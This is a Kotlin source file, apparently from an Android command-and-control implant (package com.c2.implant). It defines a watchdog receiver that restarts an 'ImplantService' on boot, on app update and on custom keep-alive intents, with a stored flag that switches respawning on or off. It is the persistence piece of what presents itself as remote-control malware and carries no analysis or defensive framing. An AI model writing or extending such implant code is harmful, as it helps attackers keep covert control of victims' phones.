package com.c2.implant.receiver

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.SharedPreferences
import android.os.Build
import android.util.Log
import com.c2.implant.ImplantService

class WatchdogReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context?, intent: Intent?) {
        if (context == null || intent == null) return
        val action = intent.action ?: return
        when (action) {
            ACTION_KEEP_ALIVE,
            ACTION_RESPAWN_SERVICE,
            Intent.ACTION_BOOT_COMPLETED,
            Intent.ACTION_MY_PACKAGE_REPLACED -> ensureRunning(context)
        }
    }

    private fun ensureRunning(ctx: Context) {
        val prefs = prefs(ctx)
        val shouldRun = prefs.getBoolean(PREF_SERVICE_ACTIVE, true)
        if (!shouldRun) {
            Log.i(TAG, "service_active=false, not respawning")
            return
        }
        if (ImplantService.instance != null) {
            Log.d(TAG, "ImplantService already alive, no respawn")
            return
        }
        try {
            val svcIntent = Intent(ctx, ImplantService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ctx.startForegroundService(svcIntent)
            } else {
                ctx.startService(svcIntent)
            }
            Log.i(TAG, "respawned ImplantService")
        } catch (e: Throwable) {
            Log.w(TAG, "startForegroundService failed, worker will retry", e)
        }
    }

    companion object {
        private const val TAG = "ImplantWatchdog"
        const val ACTION_KEEP_ALIVE = "implant.keepAlive"
        const val ACTION_RESPAWN_SERVICE = "implant.respawnService"
        const val PREFS_NAME = "implant_prefs"
        const val PREF_SERVICE_ACTIVE = "service_active"

        private fun prefs(ctx: Context): SharedPreferences =
            ctx.applicationContext.getSharedPreferences(
                PREFS_NAME, Context.MODE_PRIVATE)

        fun setServiceActive(ctx: Context, active: Boolean) {
            try {
                prefs(ctx).edit().putBoolean(PREF_SERVICE_ACTIVE, active).apply()
            } catch (_: Throwable) {}
        }

        fun isActive(ctx: Context): Boolean = try {
            prefs(ctx).getBoolean(PREF_SERVICE_ACTIVE, true)
        } catch (_: Throwable) { true }
    }
}
